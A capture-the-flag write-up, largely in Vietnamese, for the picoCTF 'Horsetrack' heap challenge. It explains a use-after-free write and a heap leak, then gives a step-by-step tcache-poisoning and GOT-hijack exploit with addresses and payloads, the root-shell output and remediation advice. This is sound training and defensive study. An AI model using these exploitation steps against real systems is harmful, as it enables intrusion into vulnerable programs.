---
title: "Horsetrack"
ctf_event: "picoCTF 2023 (picoGym)"
platform: "CyLab Security Academy (learn.cylabacademy.org)"
category: "pwn"
difficulty: "3/5 (300 pts)"
date: "2026-10-05"
operator: "r00tK1ngX"
flag: "academy{t_cache_4ll_th3_w4y_2_th4_b4nk_1ed79fe2}"
tags: [pwn, heap, tcache-poisoning, safe-linking, uaf, glibc-2.33, how2heap]
---

# 🚩 [WRITEUP] HORSETRACK (BINARY EXPLOITATION / PWN)

```
┌─[ MISSION PROFILE ]──────────────────────────────────────────────┐
│ EVENT   : picoCTF 2023  -> picoGym (CyLab Security Academy)      │
│ CAT     : Binary Exploitation (= pwn)                 PTS: 300   │
│ AUTHOR  : madStacks                                              │
│ LOAI    : INSTANCE CHALLENGE (nc + file tinh)                    │
│ ARTIFACT: vuln (ELF64, No PIE, Partial RELRO, NX, canary,        │
│           14568 B) + libc.so.6 (Debian GLIBC 2.33-1)             │
│           + ld-linux-x86-64.so.2                                 │
│ REMOTE  : nc xebec.cylabacademy.net 35825                        │
│ HINT    : https://github.com/shellphish/how2heap/                │
└──────────────────────────────────────────────────────────────────┘
```

## 01. TỔNG QUAN TÁC CHIẾN (EXECUTIVE SUMMARY)
> **Tóm tắt**: Chương trình quản lý "chuồng ngựa" (18 slot). Mỗi slot là một struct 0x10 B
> `{ char *name; int pos; int in_use; }`. Có một **menu ẩn option `0` = "head start"** (đi
> đường tắt) — nó gọi hàm reader 16 ký tự lên **con trỏ name của BẤT KỲ index nào mà
> KHÔNG kiểm tra `in_use`**. ⇒ Xoá ngựa rồi (index vẫn giữ con trỏ cũ) gọi `0` ⇒ **ghi 16
> byte thẳng vào chunk đã free** — đúng vị trí trường `next` của tcache.
>
> Chưa hết: reader tự viết (`getchar` loop) **dừng sớm khi gặp byte `0xff`** và **không ghi
> `\0`** ⇒ một allocation request 16 byte có thể được giữ **nguyên vẹn nội dung cũ** ⇒ chunk
> free vẫn còn **fd đã bị mã hoá safe-linking** ⇒ hàm in bàn đua ("Race") in ra name của
> con ngựa đó ⇒ **leak heap address**.
>
> Có leak + Partial RELRO (GOT ghi được) + No PIE (địa chỉ tuyệt đối) ⇒ **tcache poisoning
> 2 giai đoạn**: (1) `stderr = "sh"`, (2) ghi 24 byte vào `setbuf@GOT/system@GOT/printf@GOT`
> để `printf()` kế tiếp nhảy vào call-site `setbuf(stderr, 0)` ⇒ `system("sh")` ⇒ root shell.

- **Kết quả**: `academy{t_cache_4ll_th3_w4y_2_th4_b4nk_1ed79fe2}` (submit: `correct: true`).
- **Điểm chốt**: bug **không** phải overflow buffer. Nó là **UAF-write 16 byte có kiểm soát**
  (option 0) cộng với **early-return `0xff`** biến thành **heap-info leak**.

---

## 02. TRINH SÁT & MỔ XẺ MÃ NGUỒN (RECON & ROOT CAUSE ANALYSIS)

### A. Triage
```bash
file vuln            # ELF 64-bit LSB executable, interpreter ./ld-linux-x86-64.so.2
checksec --file=vuln # Partial RELRO | Canary | NX enabled | No PIE | No Symbols
strings -a vuln      # "You may try to take a head start, if you get caught you will be banned"
                     # "New spot?", "WINNER: %s", "Sleep %d", "/dev/urandom"
```
Binary bị `patchelf` gắn interpreter `./ld-linux-x86-64.so.2` + RUNPATH `./` ⇒ chạy local
bằng `./vuln` **trong thư mục src** (giống hệt môi trường remote).

Decompile: Ghidra 12.1.3 headless (`work/horsetrack_decomp.txt`, script `DecompileDump.java`).

### B. Bản đồ dữ liệu
```c
// main: p = malloc(0x120)  -> 18 slot x 0x10 B
struct stable { char *name; int pos; int in_use; };
```
| index | alloc | chunk size |
|---|---|---|
| struct | `malloc(0x120)` | 0x130 |
| 15,16,17 | `malloc(25)` (namelen 0x18) | **0x30** |
| 0,1 | `malloc(17)` (namelen 0x10) | **0x20** |

Menu: `1` add · `2` remove · `3` race · `4` exit · **`0` = head start (ẩn, không in trong menu)**.

### C. Điểm gãy logic (root cause)
```c
case 0:                                     // "head start"
  scanf("%d", &idx);
  if (idx < 0 || 0x11 < idx) puts("Invalid stable index");
  else {
      read_16bytes( *(char**)(stable + idx*0x10) );   // <== KHÔNG check in_use,
      printf("New spot? ");                           //     KHÔNG check size thật
      scanf("%d", &newpos);
      *(int*)(stable + idx*0x10 + 8) = newpos;        // pos -> điều khiển được winner
      cheated = 1;                                    // cờ "gian lận"
  }
```
`remove` (option 2) chỉ `free(name); slot->in_use = 0;` — **con trỏ KHÔNG bị NULL**.
⇒ Slot đã xoá vẫn là một **stale pointer** trỏ vào chunk đã free.
⇒ Gọi `0` lên slot đó = **write 16 byte vào đầu chunk đã free** = ghi lại `next` + `key`
của `tcache_entry` (0x20 bin) ⇒ **primitive poisoning**.

```c
static void read_n(char *dst, int n) {           // hàm đọc "tự chế"
  for (;;) {
     c = getchar();
     while (c == '\n') c = getchar();            // newline bị BỎ QUA
     if ((char)c == (char)-1) return;            // 0xFF/EOF -> return SỚM, không ghi '\0'
     if (n <= written) { while (getchar() != '\n'); *dst = 0; return; }
     *dst++ = c; written++;
  }
}
```
Hai hệ quả vàng:
1. `0xff` đầu tiên ⇒ **không byte nào được ghi** ⇒ chunk giữ nguyên dữ liệu cũ (leak!).
2. Không NUL-terminate ⇒ `%s` trong `WINNER:` / bàn đua in ra **thô** dữ liệu heap.

---

## 03. TƯ DUY NGƯỜI RA ĐỀ (CHALLENGE AUTHOR MINDSET & INTENT)

- **Vuln chủ đích**: option 0 dùng *con trỏ của slot* mà bỏ qua `in_use` ⇒ **UAF write**.
  Đây là "lỗi kinh điển" của người mới viết heap: quên `ptr = NULL` sau `free()`.
- **Bẫy / decoy**:
  * "head start" nghe như một **tính năng cheat** (và nó bật cờ `cheated` → race là
    "You have been caught cheating!" và **exit**). Rất dễ tưởng nó là dead-end — thực ra
    nó **chính là primitive**, và ta được dùng nó **nhiều lần** trước khi race.
  * Nhánh `4`/escape; prompt "New spot?" khiến tưởng chỉ đổi vị trí (vô hại).
  * Hint `how2heap` = thông điệp rõ ràng: đề này **là tcache poisoning**, không phải ROP.
- **Ý đồ thật**: ghép (a) UAF-write 16 B + (b) early-return `0xff` để (1) **leak heap**
  (vượt safe-linking của glibc 2.33) và (2) **poison tcache**. Không có PIE/Partial RELRO
  là *cố ý* — để mục tiêu cuối là **GOT** (`setbuf@GOT`), chứ không phải ROP chain.
- **Unintended**: không có PIE + `system` trong GOT/PLT ⇒ có thể còn đường ret2libc qua
  `WINNER: %s` + stack, nhưng intended ngắn và đẹp hơn: biến `stderr` thành `" sh"` rồi
  cho `printf` chạy call-site `setbuf(stderr,0)`.

---

## 04. QUY TRÌNH KHAI THÁC CHI TIẾT (STEP-BY-STEP)

**Bước 1 — Leak heap bằng fd của chunk free**
```
add 15/16/17 (namelen 0x18)  # đủ 5 ngựa mới race được
add 0  (0x10)   -> chunk A   # 0x20 bin
add 1  (0x10)   -> chunk B   # 0x20 bin
remove 0 ; remove 1          # tcache[0x20]: B -> A
add 1  payload=b"\xff", namelen=16
     -> malloc trả B, reader KHÔNG ghi gì => B->next còn nguyên giá trị đã mã hoá
race  -> bàn đua in name ngựa 1 = M = (B>>12) ^ A
```
Demangle safe-linking (heap < 2^32 vì binary **No PIE** nên `brk` nằm vùng địa chỉ thấp):
```python
o2 = (M >> 12) ^ M ;  A = (o2 >> 24) ^ o2
```
Kiểm tra: A phải `& 0xF == 0`, nằm trong khoảng heap hợp lý. Heap geometry (thứ tự malloc
xác định — **de facto** layout, không random):
```
struct=H | h15=H+0x130 | h16=H+0x150 | h17=H+0x170 | A=H+0x190 | B=H+0x1B0
=> B = A+0x20 ;  h16 = A-0x40
```

**Bước 2 — `stderr = "sh"` (0x20 bin)**
```
remove 0 ; remove 1                     # tcache[0x20]: B -> A
cheat(1, p64(0x4040E0 ^ (B>>12)) padded 16)   # B->next -> stderr@COPY
add 1 (0x10)                            # pop B  -> head = 0x4040E0
add 0 (p64(0x4040E8) + "sh\0*6")        # ghi TẠI 0x4040E0
# 0x4040E0 (stderr@COPY) = 0x4040E8, và 0x4040E8 = "sh"
```

**Bước 3 — `printf@GOT -> 0x401B90` ⇒ `system("sh")` (0x30 bin)**
```
remove 15 ; remove 16                   # tcache[0x30]: h16 -> h15
cheat(16, p64(0x404040 ^ (h16>>12)) padded 16)
add 16 (namelen 0x18)                   # pop h16 -> head = setbuf@GOT
add 15 (p64(0x401096)*2 + p64(0x401B90))
```
Vì sao 3 qword đó:
| GOT / addr | giá trị | vai trò |
|---|---|---|
| `0x404040` setbuf@GOT | `0x401096` = `system@plt+6` | `push 6; jmp PLT0` ⇒ **resolve `system`** (reloc idx 6) |
| `0x404048` system@GOT | `0x401096` | giữ nhất quán |
| `0x404050` printf@GOT | `0x401B90` | call-site `mov rax,[stderr]; mov esi,0; call setbuf@plt` |

Ngay sau đó chương trình quay lại menu và gọi `printf("Choice: ")`
⇒ nhảy vào `0x401B90` ⇒ `rdi = stderr = "sh"`, `rsi = 0` ⇒ `call setbuf@plt`
⇒ `jmp *setbuf@GOT` = `system@plt+6` ⇒ resolver gọi `system("sh")` ⇒ **shell (uid=0)**.

### 💻 PoC / Exploit Script Hoàn Chỉnh
`exploit.py` (trong thư mục challenge) — pwntools:
```bash
python3 exploit.py                 # local: src/vuln + libc/ld trong src/
python3 exploit.py REMOTE          # nc xebec.cylabacademy.net 35825
python3 exploit.py REMOTE host port
```
Script tự: leak → demangle → 2 lần poison → shell → `cat flag.txt`.
Chống lỗi thời vận: nếu payload rơi vào byte `0x0a`/`0xff` (reader không mang được) hoặc
leak bất thường → **tự đóng kết nối và thử lại** (mỗi lần connect là một ASLR mới).

---

## 05. CHIẾN LỢI PHẨM & CỜ ĐÃ CHIẾM ĐOẠT (FLAG CAPTURE)
```
$ python3 exploit.py REMOTE
[+] mangled 0x93915d8 -> chunkA 0x9398640
[+] GOT hijacked - dropping to shell
PWNED
uid=0(root) gid=0(root) groups=0(root)
academy{t_cache_4ll_th3_w4y_2_th4_b4nk_1ed79fe2}
```
- `flag.txt` nằm ở **working directory của service** (`cat flag.txt` sau khi có shell).
- Submit qua API nền tảng (`POST /api/submissions/ {challenge: 353, flag: ...}`)
  ⇒ `{"correct": true}` và `solved_by_user: true` (users_solved 232 → 233).

## 06. KIẾN THỨC VÀ BÀI HỌC RÚT RA (KEY TAKEAWAYS)
1. **"Menu ẩn" = bề mặt tấn công**: option `0` không có trong menu in ra — luôn fuzz
   `0..9` xem input nào bị nhận (decompile sẽ lộ `case 0`).
2. **`free()` mà không NULL con trỏ = UAF write**, và nếu chương trình cho ghi vào con trỏ
   đó → **tcache fd overwrite**. Đây là tổ tiên của gần nửa số heap challenge.
3. **Safe-linking (glibc ≥ 2.32)** chỉ chống *đoán* con trỏ; nó **không** chống **đọc**.
   Chỉ cần đọc được `next` đã mã hoá `((chunk>>12) ^ target)` là giải mã được, và
   với **No PIE** heap nằm vùng `< 2^32` nên chuỗi bị cắt ở `\0` là **đủ dữ liệu**.
4. **Early-return / sentinel byte** trong hàm nhập tự chế là mỏ leak: biết byte nào bị
   "nuốt" cho phép **không ghi gì** vào allocation → đọc lại metadata cũ.
5. **GOT hijack ngắn hơn ROP** khi Partial RELRO + No PIE: chỉ cần 24 byte.
   Mẹo hay dùng: ghi `system@plt+6` vào một GOT entry để **ép resolver** gọi `system`,
   rồi trỏ một call-site sẵn có (`setbuf(stderr,0)`) làm tham số `rdi` = `"sh"`.
6. **ASLR per-connection**: remote mỗi lần `nc` là một layout heap mới ⇒ exploit phải
   **tự retry** khi gặp byte xấu, không hardcode địa chỉ đã leak.

---

## 07. GÓC NHÌN PHÒNG THỦ (REMEDIATION & SECURE DESIGN)
- `free(p); p = NULL;` — và mọi API tác động lên slot phải kiểm tra `in_use` (đúng gốc bug).
- Hàm nhập phải xử lý EOF/`0xff` **và** luôn NUL-terminate (`read()`/`fgets` + `p[read]='\0'`).
- Không cho người dùng chọn "ghi vào con trỏ cũ"; nếu cần "đổi tên ngựa" thì phải
  `malloc` mới theo **đúng độ dài đã cấp phát** (lưu `size` trong struct).
- Build: **`-fPIE -pie` + Full RELRO** ⇒ triệt tiêu kịch bản GOT-hijack ở trên;
  glibc ≥ 2.34 cũng đã bỏ `__free_hook`/`__malloc_hook`.
- Nhưng nhớ: biện pháp trên chỉ nâng chi phí — **UAF write** vẫn còn thì vẫn còn đường
  (FSOP, `_IO_2_1_stdout_`…). Phòng thủ thật là **sửa vòng đời con trỏ**, không phải hardening.
